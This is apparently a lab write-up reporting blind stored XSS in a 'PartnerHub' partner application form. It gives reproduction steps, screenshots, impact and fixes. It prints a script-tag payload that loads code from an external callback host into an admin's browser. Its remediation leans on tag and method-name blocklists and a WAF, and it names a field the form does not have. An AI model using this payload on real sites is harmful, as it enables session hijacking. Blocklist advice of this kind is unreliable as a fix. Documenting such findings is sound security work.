## Title
Blind XSS - PartnerHub Partner Portal
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://partnerhub.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
The PartnerHub partner application form accepts attacker-controlled input in multiple fields, including company details, contact information, and partnership details. The submitted values are stored and later displayed in the administrative application review interface without proper output encoding. A crafted script payload referencing an XSS reporting endpoint was submitted through the application form. The callback was received from the PartnerHub administrative application page, demonstrating blind stored cross-site scripting (XSS) in the reviewer’s browser.

## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1.Open the PartnerHub partner application page: https://partnerhub.pwnedbox.site/apply.php
2.Enter a script payload containing an XSS reporting callback URL into the application fields. The tested payload used the following structure: "><script src=https://xss.report/c/akarshit></script>
3.Complete the required fields and submit the partner application.
4.Observe the application confirmation page, which displays the submitted values.
5.Log in to the administrative interface using the credentials provided by the lab.
6.Open the submitted application in the admin dashboard.
7.Observe that the submitted values are rendered in the application review page.
8.Check the XSS reporting dashboard and verify that a callback was received from the PartnerHub administrative page.
9.Review the captured page information in the callback report to confirm that the payload was processed in the admin context.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
Image 1: Payload entered into the company, country/region, contact, and phone fields. 
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/b84f27c2-592f-46c5-934a-c0a4183a74c1" />

Image 2: Application submission confirmation page showing the submitted value.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/249443b8-a43b-4d01-acdc-ea838c8a0b82" />

Image 3: PartnerHub administrative login page.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/649dda70-d588-4e5a-9863-e4a6eb4ce30a" />

Image 4: PartnerHub administrative login page.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/1aefef89-5791-46ef-841c-b5c1dad2afae" />

Image 5: Submitted application displayed in the administrative review interface.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/d1511a50-6421-4a47-8819-ee38756e1187" />

Image 6:XSS reporting dashboard showing callbacks associated with the PartnerHub administrative page.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/288e06cd-d8cf-4a02-80f0-378b2955910f" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
1.It allows attackers to hijack user session

2.It potentially leads to full account takeover

3.It allows to perform unauthorized actions within the vulnerable application

## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1.Filter out HTML tags like: <script>, <img>, <svg> from the Report Name field before saving anything to the database

2.Filter out JavaScript methods like: alert(), confirm(), prompt() so even if a tag slips through the method won't execute

3.If you're using PHP then use htmlspecialchars() function before rendering any user input back to the page

4.Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
